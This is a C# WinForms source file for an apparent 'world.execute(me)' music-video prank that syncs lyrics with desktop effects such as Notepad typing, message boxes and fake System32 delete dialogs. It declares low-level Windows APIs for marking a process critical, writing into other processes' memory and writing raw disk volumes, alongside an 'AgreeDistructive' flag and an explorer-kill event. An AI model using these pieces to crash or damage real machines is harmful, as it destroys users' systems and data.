using Microsoft.SqlServer.Server;
using Microsoft.Win32;
using System;
using System.Collections.Generic;
using System.ComponentModel;
using System.Data;
using System.Diagnostics;
using System.Drawing;
using System.IO;
using System.IO.Pipes;
using System.Linq;
using System.Net.NetworkInformation;
using System.Net.Sockets;
using System.Runtime.InteropServices;
using System.Text;
using System.Threading;
using System.Threading.Tasks;
using System.Windows.Forms;
using System.Text.RegularExpressions;
using System.Web.Script.Serialization;

namespace world_execute_me
{
    public partial class Form1 : Form
    {
        [StructLayout(LayoutKind.Sequential, CharSet = CharSet.Unicode)]
        private struct RTL_OSVERSIONINFOEX
        {
            public uint dwOSVersionInfoSize;
            public uint dwMajorVersion;
            public uint dwMinorVersion;
            public uint dwBuildNumber;
            public uint dwPlatformId;

            [MarshalAs(UnmanagedType.ByValTStr, SizeConst = 128)]
            public string szCSDVersion;

            public ushort wServicePackMajor;
            public ushort wServicePackMinor;
            public ushort wSuiteMask;
            public byte wProductType;
            public byte wReserved;
        }

        private enum LyricsTarget
        {
            Console,
            Notepad
        }

        private enum SystemMessageBoxPosition
        {
            TopCenter,
            Center,
            BottomCenter,
            Random,
            CascadeLeftTop,
            CascadeRightTop
        }

        [StructLayout(LayoutKind.Sequential)]
        private struct RECT
        {
            public int Left;
            public int Top;
            public int Right;
            public int Bottom;
        }

        [StructLayout(LayoutKind.Sequential)]
        private struct POINT
        {
            public int X;
            public int Y;
        }

        [StructLayout(LayoutKind.Sequential, CharSet = CharSet.Unicode)]
        private struct PARTITION_INFORMATION_GPT
        {
            public Guid PartitionType;
            public Guid PartitionId;
            public long Attributes;
            [MarshalAs(UnmanagedType.ByValTStr, SizeConst = 36)]
            public string Name;
        }

        [StructLayout(LayoutKind.Sequential, CharSet = CharSet.Unicode)]
        private struct PARTITION_INFORMATION_EX
        {
            public int PartitionStyle;
            public long StartingOffset;
            public long PartitionLength;
            public uint PartitionNumber;
            public byte RewritePartition;
            public byte IsServicePartition;
            public PARTITION_INFORMATION_GPT Gpt;
        }

        [StructLayout(LayoutKind.Sequential)]
        private struct DRIVE_LAYOUT_INFORMATION_GPT
        {
            public Guid DiskId;
            public long StartingUsableOffset;
            public long UsableLength;
            public uint MaxPartitionCount;
        }

        [StructLayout(LayoutKind.Sequential)]
        private struct DRIVE_LAYOUT_INFORMATION_EX
        {
            public uint PartitionStyle;
            public uint PartitionCount;
            public DRIVE_LAYOUT_INFORMATION_GPT Gpt;
            public PARTITION_INFORMATION_EX PartitionEntry;
        }

        private delegate IntPtr CbtHookProc(int code, IntPtr wParam, IntPtr lParam);
        private delegate bool EnumWindowsProc(IntPtr hWnd, IntPtr lParam);

        [StructLayout(LayoutKind.Sequential)]
        private struct LVITEM
        {
            public uint Mask;
            public int Item;
            public int SubItem;
            public uint State;
            public uint StateMask;
            public IntPtr Text;
            public int TextMaxLength;
            public int Image;
            public IntPtr Param;
            public int Indent;
            public int GroupId;
            public uint Columns;
            public IntPtr ColumnArray;
            public IntPtr ColumnFormat;
            public int Group;
        }

        [ComImport]
        [Guid("43826D1E-E718-42EE-BC55-A1E261C37BFE")]
        [InterfaceType(ComInterfaceType.InterfaceIsIUnknown)]
        private interface IShellItem
        {
        }

        [ComImport]
        [Guid("947AAB5F-0A5C-4C13-B4D6-4BF7836FC9F8")]
        [InterfaceType(ComInterfaceType.InterfaceIsIUnknown)]
        private interface IFileOperation
        {
            void Advise(IntPtr progressSink, out uint cookie);
            void Unadvise(uint cookie);
            void SetOperationFlags(uint operationFlags);
            void SetProgressMessage([MarshalAs(UnmanagedType.LPWStr)] string message);
            void SetProgressDialog(IntPtr progressDialog);
            void SetProperties(IntPtr properties);
            void SetOwnerWindow(uint ownerWindow);
            void ApplyPropertiesToItem(IShellItem item);
            void ApplyPropertiesToItems(IntPtr items);
            void RenameItem(IShellItem item, [MarshalAs(UnmanagedType.LPWStr)] string newName, IntPtr progressSink);
            void RenameItems(IntPtr items, [MarshalAs(UnmanagedType.LPWStr)] string newName, IntPtr progressSink);
            void MoveItem(IShellItem item, IShellItem destinationFolder, [MarshalAs(UnmanagedType.LPWStr)] string newName, IntPtr progressSink);
            void MoveItems(IntPtr items, IShellItem destinationFolder, IntPtr progressSink);
            void CopyItem(IShellItem item, IShellItem destinationFolder, [MarshalAs(UnmanagedType.LPWStr)] string copyName, IntPtr progressSink);
            void CopyItems(IntPtr items, IShellItem destinationFolder, IntPtr progressSink);
            void DeleteItem(IShellItem item, IntPtr progressSink);
            void DeleteItems(IntPtr items, IntPtr progressSink);
            void NewItem(IShellItem destinationFolder, uint fileAttributes, [MarshalAs(UnmanagedType.LPWStr)] string name, [MarshalAs(UnmanagedType.LPWStr)] string templateName, IntPtr progressSink);
            void PerformOperations();
            void GetAnyOperationsAborted([MarshalAs(UnmanagedType.Bool)] out bool aborted);
        }

        [ComImport]
        [Guid("3AD05575-8857-4850-9277-11B85BDB8E09")]
        private class FileOperation
        {
        }

        private sealed class LyricWord
        {
            public int StartMs { get; set; }
            public int DurationMs { get; set; }
            public string Text { get; set; }
        }

        private sealed class LyricLine
        {
            public int StartMs { get; set; }
            public int DurationMs { get; set; }
            public List<LyricWord> Words { get; set; }
        }

        private sealed class TimelineEvent
        {
            public int TimeMs { get; set; }
            public string Action { get; set; }
            public int? LineStartMs { get; set; }
            public int? DeleteFileIndex { get; set; }
            public int? NumberIndex { get; set; }
        }

        private sealed class ActiveLyric
        {
            public LyricLine Line { get; set; }
            public int NextWordIndex { get; set; }
            public int NextCharacterIndex { get; set; }
            public string DisplayedText { get; set; }
            public bool HasStarted { get; set; }
            public bool IsCatchUp { get; set; }
            public int CatchUpStartMs { get; set; }
            public int CatchUpDurationMs { get; set; }
            public Process NotepadProcess { get; set; }
            public Point NotepadPosition { get; set; }
            public bool NotepadPositioned { get; set; }
        }

        Process notepadProcess;
        private readonly List<Process> notepadProcesses = new List<Process>();
        private const int NotepadCascadeX = 70;
        private const int NotepadCascadeY = 70;
        private Point nextNotepadPosition;
        private bool hasNotepadPosition;
        private CancellationTokenSource drawShellCancellation;
        private int notepadBlinkStartMs = -1;
        private int notepadBlinkEndMs = -1;
        private bool notepadBlinkVisible = true;
        // ====== 1. 设置桌面壁纸 ======
        [DllImport("user32.dll", SetLastError = true)]
        static extern bool SystemParametersInfo(uint uiAction, uint uiParam, string pvParam, uint fWinIni);
        const uint SPI_SETDESKWALLPAPER = 0x0014;
        const uint SPIF_UPDATEINIFILE = 0x01;
        const uint SPIF_SENDWININICHANGE = 0x02;

        // ====== 2. 查找 & 隐藏窗口 ======
        [DllImport("user32.dll", SetLastError = true)]
        static extern IntPtr FindWindow(string lpClassName, string lpWindowName);

        [DllImport("user32.dll")]
        static extern bool ShowWindow(IntPtr hWnd, int nCmdShow);

        [DllImport("user32.dll", SetLastError = true)]
        static extern IntPtr FindWindowEx(IntPtr hwndParent, IntPtr hwndChildAfter, string lpszClass, string lpszWindow);

        [DllImport("user32.dll", CharSet = CharSet.Auto)]
        static extern IntPtr SendMessage(IntPtr hWnd, uint Msg, IntPtr wParam, string lParam);

        [DllImport("user32.dll")]
        static extern IntPtr SendMessage(IntPtr hWnd, uint Msg, IntPtr wParam, IntPtr lParam);

        [DllImport("user32.dll", SetLastError = true)]
        static extern IntPtr SetWindowsHookEx(int idHook, CbtHookProc hookProc, IntPtr hMod, uint threadId);

        [DllImport("user32.dll", SetLastError = true)]
        static extern bool UnhookWindowsHookEx(IntPtr hook);

        [DllImport("user32.dll")]
        static extern IntPtr CallNextHookEx(IntPtr hook, int code, IntPtr wParam, IntPtr lParam);

        [DllImport("kernel32.dll")]
        static extern uint GetCurrentThreadId();

        [DllImport("user32.dll", CharSet = CharSet.Unicode, EntryPoint = "MessageBoxW")]
        static extern int ShowNativeMessageBox(IntPtr hWnd, string text, string caption, uint type);

        [DllImport("user32.dll", SetLastError = true)]
        static extern bool SetWindowPos(IntPtr hWnd, IntPtr hWndInsertAfter, int x, int y, int cx, int cy, uint flags);

        [DllImport("user32.dll")]
        static extern bool GetWindowRect(IntPtr hWnd, out RECT rect);

        [DllImport("user32.dll", CharSet = CharSet.Unicode, SetLastError = true)]
        static extern bool SetWindowText(IntPtr hWnd, string text);

        [DllImport("user32.dll")]
        static extern int GetWindowTextLength(IntPtr hWnd);

        [DllImport("user32.dll")]
        static extern bool EnumChildWindows(IntPtr hWndParent, EnumWindowsProc enumProc, IntPtr lParam);

        [DllImport("user32.dll", CharSet = CharSet.Unicode)]
        static extern int GetClassName(IntPtr hWnd, StringBuilder className, int maxCount);

        [DllImport("user32.dll")]
        static extern uint GetWindowThreadProcessId(IntPtr hWnd, out uint processId);

        [DllImport("user32.dll")]
        static extern bool IsWindow(IntPtr hWnd);

        [DllImport("user32.dll")]
        static extern bool PostMessage(IntPtr hWnd, uint msg, IntPtr wParam, IntPtr lParam);

        [DllImport("user32.dll", SetLastError = true)]
        static extern int GetWindowLong(IntPtr hWnd, int index);

        [DllImport("user32.dll", SetLastError = true)]
        static extern int SetWindowLong(IntPtr hWnd, int index, int newLong);

        [DllImport("user32.dll", SetLastError = true)]
        static extern bool SetLayeredWindowAttributes(IntPtr hWnd, uint colorKey, byte alpha, uint flags);

        [DllImport("user32.dll")]
        static extern IntPtr GetDC(IntPtr hWnd);

        [DllImport("user32.dll")]
        static extern IntPtr GetWindowDC(IntPtr hWnd);

        [DllImport("user32.dll")]
        static extern IntPtr LoadIcon(IntPtr hInstance, IntPtr lpIconName);

        [DllImport("user32.dll")]
        static extern bool DrawIcon(IntPtr hDC, int x, int y, IntPtr hIcon);

        [DllImport("user32.dll")]
        static extern int ReleaseDC(IntPtr hWnd, IntPtr hDc);

        [DllImport("kernel32.dll", CharSet = CharSet.Unicode, SetLastError = true)]
        static extern IntPtr LoadLibrary(string lpFileName);

        [DllImport("kernel32.dll", SetLastError = true)]
        static extern bool FreeLibrary(IntPtr hModule);

        [DllImport("gdi32.dll")]
        static extern bool PatBlt(IntPtr hDc, int x, int y, int width, int height, uint rasterOperation);

        [DllImport("gdi32.dll")]
        static extern int GetDeviceCaps(IntPtr hDc, int index);

        [DllImport("gdi32.dll")]
        static extern bool StretchBlt(IntPtr hdcDest, int xDest, int yDest, int widthDest, int heightDest, IntPtr hdcSrc, int xSrc, int ySrc, int widthSrc, int heightSrc, uint rasterOperation);

        [DllImport("gdi32.dll")]
        static extern bool PlgBlt(IntPtr hdcDest, [In] POINT[] destinationPoints, IntPtr hdcSrc, int xSrc, int ySrc, int widthSrc, int heightSrc, IntPtr maskBitmap, int xMask, int yMask);

        [DllImport("user32.dll")]
        static extern IntPtr GetDesktopWindow();

        [DllImport("user32.dll")]
        static extern bool RedrawWindow(IntPtr hWnd, IntPtr updateRect, IntPtr updateRegion, uint flags);

        [DllImport("kernel32.dll", SetLastError = true)]
        static extern IntPtr OpenProcess(uint desiredAccess, bool inheritHandle, uint processId);

        [DllImport("kernel32.dll", SetLastError = true)]
        static extern IntPtr VirtualAllocEx(IntPtr process, IntPtr address, UIntPtr size, uint allocationType, uint protect);

        [DllImport("kernel32.dll", SetLastError = true)]
        static extern bool VirtualFreeEx(IntPtr process, IntPtr address, UIntPtr size, uint freeType);

        [DllImport("kernel32.dll", SetLastError = true)]
        static extern bool WriteProcessMemory(IntPtr process, IntPtr address, IntPtr buffer, UIntPtr size, out UIntPtr bytesWritten);

        [DllImport("kernel32.dll", SetLastError = true)]
        static extern bool CloseHandle(IntPtr handle);

        [DllImport("kernel32.dll", SetLastError = true)]
        static extern bool GetFirmwareType(out uint firmwareType);

        [DllImport("kernel32.dll", SetLastError = true, CharSet = CharSet.Unicode)]
        static extern IntPtr FindFirstVolume(StringBuilder lpszVolumeName, uint cchBufferLength);

        [DllImport("kernel32.dll", SetLastError = true, CharSet = CharSet.Unicode)]
        static extern bool FindNextVolume(IntPtr hFindVolume, StringBuilder lpszVolumeName, uint cchBufferLength);

        [DllImport("kernel32.dll", SetLastError = true)]
        static extern bool FindVolumeClose(IntPtr hFindVolume);

        [DllImport("kernel32.dll", SetLastError = true, CharSet = CharSet.Unicode)]
        static extern Microsoft.Win32.SafeHandles.SafeFileHandle CreateFileW(
            string lpFileName, uint dwDesiredAccess, uint dwShareMode,
            IntPtr lpSecurityAttributes, uint dwCreationDisposition,
            uint dwFlagsAndAttributes, IntPtr hTemplateFile);

        [DllImport("kernel32.dll", SetLastError = true)]
        static extern bool WriteFile(Microsoft.Win32.SafeHandles.SafeFileHandle hFile,
            byte[] lpBuffer, uint nNumberOfBytesToWrite, out uint lpNumberOfBytesWritten,
            IntPtr lpOverlapped);

        [DllImport("kernel32.dll", SetLastError = true)]
        static extern bool DeviceIoControl(Microsoft.Win32.SafeHandles.SafeFileHandle hDevice,
            uint dwIoControlCode, IntPtr lpInBuffer, uint nInBufferSize,
            IntPtr lpOutBuffer, uint nOutBufferSize, out uint lpBytesReturned, IntPtr lpOverlapped);

        [DllImport("shell32.dll", CharSet = CharSet.Unicode, PreserveSig = false)]
        static extern void SHCreateItemFromParsingName(string path, IntPtr bindContext, ref Guid riid, out IShellItem shellItem);

        [DllImport("ole32.dll")]
        static extern int OleInitialize(IntPtr reserved);

        [DllImport("ole32.dll")]
        static extern void OleUninitialize();

        [DllImport("ntdll.dll")]
        private static extern int RtlAdjustPrivilege(uint privilege, byte enable, byte currentThread, out byte previousValue);

        [DllImport("ntdll.dll")]
        private static extern int RtlSetProcessIsCritical(byte newValue, out byte previousValue, byte needScb);

        [DllImport("ntdll.dll")]
        private static extern int RtlGetVersion(ref RTL_OSVERSIONINFOEX versionInfo);

        const uint WM_SETTEXT = 0x000C;
        const uint WM_CLOSE = 0x0010;
        const uint FOF_WANTNUKEWARNING = 0x4000;
        const uint EM_SETSEL = 0x00B1;
        const uint EM_REPLACESEL = 0x00C2;
        const uint LVM_FIRST = 0x1000;
        const uint LVM_GETITEMCOUNT = LVM_FIRST + 4;
        const uint LVM_SETITEMTEXTW = LVM_FIRST + 116;
        const uint LVIF_TEXT = 0x0001;
        const uint PROCESS_VM_OPERATION = 0x0008;
        const uint PROCESS_VM_READ = 0x0010;
        const uint PROCESS_VM_WRITE = 0x0020;
        const uint MEM_COMMIT = 0x1000;
        const uint MEM_RESERVE = 0x2000;
        const uint MEM_RELEASE = 0x8000;
        const uint PAGE_READWRITE = 0x04;
        const int GWL_EXSTYLE = -20;
        const int WS_EX_LAYERED = 0x00080000;
        const uint LWA_ALPHA = 0x00000002;
        const int WH_CBT = 5;
        const int HCBT_ACTIVATE = 5;
        const uint MB_OK = 0x00000000;
        const uint MB_ICONERROR = 0x00000010;
        const uint SWP_NOSIZE = 0x0001;
        const uint SWP_NOZORDER = 0x0004;
        const uint DSTINVERT = 0x00550009;
        const uint SRCCOPY = 0x00CC0020;
        const uint RDW_INVALIDATE = 0x0001;
        const uint RDW_ERASE = 0x0004;
        const uint RDW_ALLCHILDREN = 0x0080;
        const uint RDW_UPDATENOW = 0x0100;
        const int DESKTOPVERTRES = 117;
        const int DESKTOPHORZRES = 118;
        const int DrawShellDurationMs = 8000;
        const int DrawShellIntervalMs = 20;
        const int DrawShellIconSize = 32;

        public static void SendToNotepad(string text)
        {
            // 找到记事本窗口
            IntPtr hNotepad = FindWindow("Notepad", null);
            if (hNotepad == IntPtr.Zero)
            {
                Console.WriteLine("找不到 Notepad.exe 窗口");
                return;
            }

            // 找到编辑框
            IntPtr hEdit = FindWindowEx(hNotepad, IntPtr.Zero, "Edit", null);
            if (hEdit == IntPtr.Zero)
            {
                Console.WriteLine("找不到 Edit 控件");
                return;
            }

            // 设置文本
            SendMessage(hEdit, WM_SETTEXT, IntPtr.Zero, text);
        }

        private static void AppendToNotepad(string text)
        {
            IntPtr hNotepad = FindWindow("Notepad", null);
            if (hNotepad == IntPtr.Zero)
            {
                return;
            }

            IntPtr hEdit = FindWindowEx(hNotepad, IntPtr.Zero, "Edit", null);
            if (hEdit == IntPtr.Zero)
            {
                return;
            }

            SendMessage(hEdit, EM_SETSEL, new IntPtr(-1), new IntPtr(-1));
            SendMessage(hEdit, EM_REPLACESEL, IntPtr.Zero, text);
        }

        const int SW_HIDE = 0;
        const int SW_SHOW = 5;
        const int SW_SHOWNOACTIVATE = 4;
        const int SW_MINIMIZE = 6;
        const int SW_RESTORE = 9;
        private Stopwatch stopwatch = new Stopwatch();
        private string console_text = "root@localhost:~# ";
        private int nextTriggerIndex = 0;
        // 逐词歌词相对音频时间轴的统一偏移量；正数表示歌词延后显示。
        private const int LyricsOffsetMs = 100;
        // Notepad 的最后一个词需预留完成输入的时间。
        private const int NotepadFinalWordLeadMs = 60;
        // 记事本窗口在正式打字时间前预先显示，以避免窗口启动影响字符时间轴。
        private const int NotepadWindowLeadMs = 100;
        private List<LyricLine> lyrics = new List<LyricLine>();
        private List<TimelineEvent> timeline = new List<TimelineEvent>();
        private ActiveLyric activeConsoleLyric;
        private ActiveLyric activeNotepadLyric;
        private readonly Queue<LyricLine> consoleLyricsQueue = new Queue<LyricLine>();
        private readonly Queue<LyricLine> notepadLyricsQueue = new Queue<LyricLine>();
        private readonly object messageBoxesLock = new object();
        private readonly List<IntPtr> messageBoxes = new List<IntPtr>();
        private readonly object deleteDialogsLock = new object();
        private readonly List<IntPtr> deleteDialogs = new List<IntPtr>();
        private Point nextDeleteDialogPosition;
        private bool hasDeleteDialogPosition;
        private string executionDeleteCopyDirectory;
        private string originalWallpaperPath;
        private bool wallpaperChanged;
        // 删除框源文件：仅用于生成临时副本，永不直接删除这些路径。
        const string System32Path = "C:\\Windows\\System32\\";
        private readonly string[] executeDeleteFiles =
        {
            Path.GetFullPath(Path.Combine(System32Path, "taskmgr.exe")),
            Path.GetFullPath(Path.Combine(System32Path, "cmd.exe")),
            Path.GetFullPath(Path.Combine(System32Path, "svchost.exe")),
            Path.GetFullPath(Path.Combine(System32Path, "advapi32.dll")),
            Path.GetFullPath(Path.Combine(System32Path, "comctl32.dll")),
            Path.GetFullPath(Path.Combine(System32Path, "comdlg32.dll")),
            Path.GetFullPath(Path.Combine(System32Path, "gdi32.dll")),
            Path.GetFullPath(Path.Combine(System32Path, "kernel32.dll")),
            Path.GetFullPath(Path.Combine(System32Path, "ole32.dll")),
            Path.GetFullPath(Path.Combine(System32Path, "shell32.dll")),
            Path.GetFullPath(Path.Combine(System32Path, "shlwapi.dll")),
            Path.GetFullPath(Path.Combine(System32Path, "user32.dll")),
            Path.GetFullPath(Path.Combine(System32Path, "winmm.dll"))
        };
        private readonly string[] executeDeleteCopies = new string[13];
        private readonly Random random = new Random();
        private const int MessageBoxCascadeOffset = 50;
        private Point nextLeftTopMessageBoxPosition;
        private Point nextRightTopMessageBoxPosition;
        private bool hasLeftTopMessageBoxPosition;
        private bool hasRightTopMessageBoxPosition;
        private int desktopShrinkInset;
        private Process servicesProcess;
        private IntPtr servicesListView;
        private string pendingServicesLyric;
        private bool servicesWindowMinimized;
        private int servicesLyricVersion;
        private Process runDialogProcess;
        private IntPtr runDialogHandle;
        private Process executionCommandProcess;
        private int commandTitleTypingVersion;
        private readonly System.Media.SoundPlayer audioPlayer = new System.Media.SoundPlayer();
        private Process trappedProcess;
        private int trappedScreenEffectVersion;
        private const string TrappedPipeName = "world-execute-me-trapped";
        private readonly bool agreeDistructive;
        private bool isExiting;
        public static bool AgreeDistructive { get; private set; }
        private void Balloon_tip(string text, string caption, int num, bool t_f)
        {
            notifyIcon1.Icon = SystemIcons.Information;
            notifyIcon1.Visible = true;
            if(t_f)
            {
                notifyIcon1.ShowBalloonTip(num, caption, text, ToolTipIcon.Error);
            }
            else
            {
                notifyIcon1.ShowBalloonTip(num, caption, text, ToolTipIcon.Info);
            }
        }
        private void LoadLyricsAndTimeline()
        {
            string lyricsPath = Path.Combine(AppDomain.CurrentDomain.BaseDirectory, "lyrics.json");
            if (!File.Exists(lyricsPath))
            {
                throw new FileNotFoundException("找不到 lyrics.json。", lyricsPath);
            }

            JavaScriptSerializer serializer = new JavaScriptSerializer();
            Dictionary<string, object> document = serializer.DeserializeObject(File.ReadAllText(lyricsPath, Encoding.UTF8)) as Dictionary<string, object>;
            Dictionary<string, object> yrc = document["yrc"] as Dictionary<string, object>;
            string yrcText = yrc["lyric"] as string;

            lyrics = ParseYrc(yrcText);
            timeline = ParseTimeline(document);
            timeline.AddRange(CreateLockTimeline());
            timeline.AddRange(CreateInterludeMessageTimeline());
            timeline.AddRange(CreateExecutionDeleteTimeline());
            timeline.AddRange(CreateNumberFormTimeline());
            timeline.AddRange(CreateFinalVerseTimeline());
            timeline.AddRange(CreateLoveTimeline());
            timeline = timeline.OrderBy(item => item.TimeMs).ToList();
            ConfigureFinalNotepadBlink();
        }

        private void ConfigureFinalNotepadBlink()
        {
            TimelineEvent lastNotepadEvent = null;
            foreach (TimelineEvent timelineEvent in timeline)
            {
                if (timelineEvent.Action == "lyric.notepad")
                {
                    lastNotepadEvent = timelineEvent;
                }
            }
            if (lastNotepadEvent == null)
            {
                return;
            }

            int lineStartMs = lastNotepadEvent.LineStartMs ?? lastNotepadEvent.TimeMs;
            LyricLine line = lyrics.OrderBy(item => Math.Abs(item.StartMs - lineStartMs)).FirstOrDefault();
            if (line == null)
            {
                return;
            }

            int lineEndMs = line.StartMs + line.DurationMs;
            notepadBlinkStartMs = Math.Max(0, lineEndMs - 1000);
            notepadBlinkEndMs = lineEndMs;
            notepadBlinkVisible = true;
        }

        private List<TimelineEvent> CreateLockTimeline()
        {
            return new List<TimelineEvent>
            {
                new TimelineEvent { TimeMs = 13890, Action = "command.lock" }
            };
        }

        private List<TimelineEvent> CreateInterludeMessageTimeline()
        {
            int[] leftTopTimes = { 135216, 136807, 137985, 138908, 141782, 142107, 143285, 143639, 146042, 146501 };
            int[] rightTopTimes = { 140278, 140742, 142716, 144655, 145369, 147192, 147517 };
            List<TimelineEvent> result = new List<TimelineEvent>();

            foreach (int time in leftTopTimes)
            {
                result.Add(new TimelineEvent { TimeMs = time, Action = "message.cascadeLeftTop" });
            }

            foreach (int time in rightTopTimes)
            {
                result.Add(new TimelineEvent { TimeMs = time, Action = "message.cascadeRightTop" });
            }

            result.Add(new TimelineEvent { TimeMs = 147870, Action = "message.clear" });
            return result;
        }

        private List<TimelineEvent> CreateExecutionDeleteTimeline()
        {
            int[] executionTimes = { 147870, 148800, 149760, 150570, 151560, 152520, 153420, 154320, 155280, 156210, 157140, 157980, 161670 };
            List<TimelineEvent> result = new List<TimelineEvent>();

            for (int index = 0; index < executionTimes.Length; index++)
            {
                result.Add(new TimelineEvent
                {
                    TimeMs = executionTimes[index],
                    Action = "file.deleteExecute",
                    DeleteFileIndex = index
                });
            }

            result.Add(new TimelineEvent { TimeMs = 162600, Action = "file.deleteExecute.close" });
            result.Add(new TimelineEvent { TimeMs = 205860, Action = "effect.safeModeCleanup" });
            return result;
        }

        private List<TimelineEvent> CreateNumberFormTimeline()
        {
            int[] numberTimes = { 158970, 159360, 159810, 160230, 160680, 161190 };
            List<TimelineEvent> result = new List<TimelineEvent>
            {
                new TimelineEvent { TimeMs = numberTimes[0], Action = "form.numbers.open" }
            };

            for (int index = 0; index < numberTimes.Length; index++)
            {
                result.Add(new TimelineEvent
                {
                    TimeMs = numberTimes[index],
                    Action = "form.numbers.check",
                    NumberIndex = index
                });
            }

            result.Add(new TimelineEvent { TimeMs = 161670, Action = "form.numbers.close" });
            return result;
        }

        private List<TimelineEvent> CreateFinalVerseTimeline()
        {
            return new List<TimelineEvent>
            {
                new TimelineEvent { TimeMs = 162780, Action = "effect.finalVerseStart" },
                new TimelineEvent { TimeMs = 163590, Action = "lyric.console", LineStartMs = 163590 },
                new TimelineEvent { TimeMs = 165390, Action = "toast.execution" },
                new TimelineEvent { TimeMs = 165390, Action = "effect.killExplorer" },
                new TimelineEvent { TimeMs = 166320, Action = "lyric.console", LineStartMs = 166320 },
                new TimelineEvent { TimeMs = 167250, Action = "lyric.console", LineStartMs = 167250 },
                new TimelineEvent { TimeMs = 169110, Action = "form.run.open" },
                new TimelineEvent { TimeMs = 170010, Action = "form.run.close" },
                new TimelineEvent { TimeMs = 170010, Action = "lyric.console", LineStartMs = 170010 },
                new TimelineEvent { TimeMs = 171900, Action = "lyric.console", LineStartMs = 171900 },
                new TimelineEvent { TimeMs = 172860, Action = "command.ping.open" },
                new TimelineEvent { TimeMs = 173760, Action = "lyric.console", LineStartMs = 173760 },
                new TimelineEvent { TimeMs = 173760, Action = "command.ping.title", LineStartMs = 173760 },
                new TimelineEvent { TimeMs = 175080, Action = "lyric.console", LineStartMs = 175080 },
                new TimelineEvent { TimeMs = 175080, Action = "command.ping.title", LineStartMs = 175080 },
                new TimelineEvent { TimeMs = 177330, Action = "command.ping.close" }
            };
        }

        private List<TimelineEvent> CreateLoveTimeline()
        {
            return new List<TimelineEvent>
            {
                new TimelineEvent { TimeMs = 177360, Action = "effect.loveStart" },
                new TimelineEvent { TimeMs = 177360, Action = "form.loveQuiz.question", NumberIndex = 0 },
                new TimelineEvent { TimeMs = 177870, Action = "form.loveQuiz.answer", NumberIndex = 0 },
                new TimelineEvent { TimeMs = 178380, Action = "lyric.console", LineStartMs = 178380 },
                new TimelineEvent { TimeMs = 178380, Action = "form.loveQuiz.question", NumberIndex = 1 },
                new TimelineEvent { TimeMs = 179355, Action = "form.loveQuiz.answer", NumberIndex = 1 },
                new TimelineEvent { TimeMs = 180330, Action = "lyric.console", LineStartMs = 180330 },
                new TimelineEvent { TimeMs = 180330, Action = "form.loveQuiz.question", NumberIndex = 2 },
                new TimelineEvent { TimeMs = 180675, Action = "form.loveQuiz.answer", NumberIndex = 2 },
                new TimelineEvent { TimeMs = 181020, Action = "lyric.console", LineStartMs = 181020 },
                new TimelineEvent { TimeMs = 181020, Action = "form.loveQuiz.question", NumberIndex = 3 },
                new TimelineEvent { TimeMs = 181485, Action = "form.loveQuiz.answer", NumberIndex = 3 },
                new TimelineEvent { TimeMs = 181950, Action = "lyric.console", LineStartMs = 181950 },
                new TimelineEvent { TimeMs = 181950, Action = "form.loveQuiz.question", NumberIndex = 4 },
                new TimelineEvent { TimeMs = 183015, Action = "form.loveQuiz.answer", NumberIndex = 4 },
                new TimelineEvent { TimeMs = 183500, Action = "form.loveQuiz.null" },
                new TimelineEvent { TimeMs = 184080, Action = "lyric.console", LineStartMs = 184080 },
                new TimelineEvent { TimeMs = 184080, Action = "form.loveQuiz.close" },
                new TimelineEvent { TimeMs = 184770, Action = "lyric.console", LineStartMs = 184770 },
                new TimelineEvent { TimeMs = 184770, Action = "form.math.open" },
                new TimelineEvent { TimeMs = 187770, Action = "lyric.console", LineStartMs = 187770 },
                new TimelineEvent { TimeMs = 188460, Action = "lyric.console", LineStartMs = 188460 },
                new TimelineEvent { TimeMs = 188460, Action = "form.math.close" },
                new TimelineEvent { TimeMs = 188460, Action = "effect.trapped.start" },
                new TimelineEvent { TimeMs = 189870, Action = "lyric.console", LineStartMs = 189870 },
                new TimelineEvent { TimeMs = 190710, Action = "lyric.console", LineStartMs = 190710 },
                new TimelineEvent { TimeMs = 190710, Action = "effect.trapped.freeze" },
                new TimelineEvent { TimeMs = 191430, Action = "lyric.console", LineStartMs = 191430 },
                new TimelineEvent { TimeMs = 193380, Action = "effect.trapped.stop" }
            };
        }

        private List<LyricLine> ParseYrc(string yrcText)
        {
            Regex linePattern = new Regex(@"^\[(?<start>\d+),(?<duration>\d+)\](?<words>.*)$");
            Regex wordPattern = new Regex(@"\((?<start>\d+),(?<duration>\d+),\d+\)(?<text>.*?)(?=\(\d+,\d+,\d+\)|$)");
            List<LyricLine> result = new List<LyricLine>();

            foreach (string textLine in yrcText.Split(new[] { "\r\n", "\n" }, StringSplitOptions.RemoveEmptyEntries))
            {
                Match lineMatch = linePattern.Match(textLine);
                if (!lineMatch.Success)
                {
                    continue;
                }

                LyricLine line = new LyricLine
                {
                    StartMs = int.Parse(lineMatch.Groups["start"].Value),
                    DurationMs = int.Parse(lineMatch.Groups["duration"].Value),
                    Words = new List<LyricWord>()
                };

                foreach (Match wordMatch in wordPattern.Matches(lineMatch.Groups["words"].Value))
                {
                    line.Words.Add(new LyricWord
                    {
                        StartMs = int.Parse(wordMatch.Groups["start"].Value),
                        DurationMs = int.Parse(wordMatch.Groups["duration"].Value),
                        Text = wordMatch.Groups["text"].Value
                    });
                }

                if (line.Words.Count > 0)
                {
                    result.Add(line);
                }
            }

            return result.OrderBy(line => line.StartMs).ToList();
        }

        private List<TimelineEvent> ParseTimeline(Dictionary<string, object> document)
        {
            object[] rawTimeline = document["timeline"] as object[];
            List<TimelineEvent> result = new List<TimelineEvent>();

            foreach (Dictionary<string, object> item in rawTimeline)
            {
                TimelineEvent timelineEvent = new TimelineEvent
                {
                    TimeMs = Convert.ToInt32(item["time"]),
                    Action = item["action"] as string
                };

                if (item.ContainsKey("lineStart"))
                {
                    timelineEvent.LineStartMs = Convert.ToInt32(item["lineStart"]);
                }

                result.Add(timelineEvent);
            }

            return result.OrderBy(item => item.TimeMs).ToList();
        }

        private void Print_Lyrics(string s, double start_time, double stop_time)
        {
            StartLyrics(LyricsTarget.Console, (int)Math.Round(start_time * 1000));
        }

        private void init_notepad()
        {
            hasNotepadPosition = false;
        }
        private void CloseNotepad()
        {
            foreach (Process process in notepadProcesses.ToArray())
            {
                EndStartedProcess(process);
            }

            notepadProcesses.Clear();
            notepadProcess = null;
        }
        private void Type_Lyrics(string s, double start_time, double stop_time)
        {
            StartLyrics(LyricsTarget.Notepad, (int)Math.Round(start_time * 1000));
        }

        private void StartLyrics(LyricsTarget target, int lineStartMs)
        {
            LyricLine line = lyrics.OrderBy(item => Math.Abs(item.StartMs - lineStartMs)).FirstOrDefault();
            if (line == null)
            {
                return;
            }

            int currentMs = (int)stopwatch.Elapsed.TotalMilliseconds;
